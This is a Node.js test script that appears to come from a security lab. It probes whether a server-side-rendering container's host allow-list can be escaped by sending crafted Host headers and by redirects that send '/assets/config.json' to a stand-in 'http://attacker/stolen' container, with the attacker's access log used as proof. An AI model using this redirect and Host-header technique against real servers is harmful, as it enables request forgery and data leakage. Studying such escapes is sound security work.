/**
 * Does the escape reach another name, or only another port of the same one?
 *
 * Two nginx containers on one network, 'victim' and 'attacker'. They are DNS names, resolved by
 * name, exactly as a public domain is. The allow-list holds 'victim' and never 'attacker'.
 * Ground truth is the attacker container's own access log.
 */
import net from 'node:net';
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { setTimeout as sleep } from 'node:timers/promises';
import { save } from './fuzz.mjs';

const PORT = 4020;
const LOG = new URL('./logs2/attacker.log', import.meta.url);

const req = (host, timeoutMs = 15_000) =>
  new Promise((resolve) => {
    const s = net.connect(PORT, '127.0.0.1');
    let data = '';
    let done = false;
    const fin = (o) => {
      if (done) return;
      done = true;
      clearTimeout(t);
      s.destroy();
      resolve(o);
    };
    const t = setTimeout(() => fin({ outcome: 'timeout' }), timeoutMs);
    s.on('connect', () =>
      s.write(`GET /products/42 HTTP/1.1\r\nHost: ${host}\r\nAccept: text/html\r\nConnection: close\r\n\r\n`),
    );
    s.on('data', (c) => (data += c.toString('latin1')));
    const parse = () => {
      const m = /^HTTP\/1\.[01] (\d{3})/.exec(data);
      const i = data.indexOf('\r\n\r\n');
      fin(m ? { outcome: 'response', status: Number(m[1]), body: i >= 0 ? data.slice(i + 4) : '' } : { outcome: 'closed' });
    };
    s.on('end', parse);
    s.on('close', () => (data ? parse() : fin({ outcome: 'closed' })));
    s.on('error', (e) => (data ? parse() : fin({ outcome: e.code })));
  });

const size = () => { try { return fs.statSync(LOG).size; } catch { return 0; } };
const since = (o) => {
  try {
    const b = fs.readFileSync(LOG);
    return b.subarray(o).toString('utf8').split('\n').map((l) => l.trim()).filter(Boolean);
  } catch { return []; }
};
const up = (allowed) => {
  execFileSync('docker', ['compose', 'up', '-d', '--force-recreate', 'ssr2'], {
    env: { ...process.env, SSR2_ALLOWED: allowed },
    cwd: new URL('.', import.meta.url).pathname.replace(/^\//, ''),
    stdio: 'ignore',
  });
};
const alive = () => execFileSync('docker', ['inspect', '-f', '{{.State.Status}}', 'ng-lab-ssr2'], { encoding: 'utf8' }).trim();

async function settle() {
  for (let i = 0; i < 90; i++) {
    const r = await req('victim', 3000);
    if (r.outcome === 'response') return;
    await sleep(500);
  }
}

const rows = [];
async function shot(id, allowed, host, note) {
  const before = size();
  const r = await req(host);
  await sleep(600);
  const row = {
    id,
    allowedHosts: allowed,
    sentHost: host,
    note,
    client: r.outcome === 'response' ? `HTTP ${r.status}` : r.outcome,
    attackerLog: since(before),
    crossNameHit: /CROSS-NAME-HIT/.test(r.body ?? '') || since(before).length > 0,
    bodyToVisitor: (r.body ?? '').slice(0, 220).replace(/\s+/g, ' '),
    container: alive(),
  };
  rows.push(row);
  console.log(`  ${id.padEnd(28)} allow=${allowed.padEnd(8)} Host=${host.padEnd(10)} client=${row.client.padEnd(12)} attacker-hit=${row.attackerLog.length} ssr2=${row.container}`);
  if (row.container !== 'running') { up(allowed); await settle(); }
  return row;
}

console.log('suite: does the escape reach another NAME\n');
console.log('[allowedHosts = victim]  attacker is not on the list');
up('victim'); await settle();
await shot('control-name-attacker', 'victim', 'attacker', 'naming attacker directly');
await shot('redirect-to-attacker-200', 'victim', 'victim', 'victim 302s /assets/config.json to http://attacker/stolen');
await shot('redirect-to-attacker-403', 'victim', 'victim:81', 'victim:81 302s it to http://attacker/kill');

console.log('\n[allowedHosts = *]');
up('*'); await settle();
await shot('star-name-attacker', '*', 'attacker', 'naming attacker directly, no redirect needed');

console.log('\n--- attacker container access log ---');
for (const r of rows) for (const l of r.attackerLog) console.log(`  ${r.id.padEnd(28)} ${l}`);
save('crossname', rows);
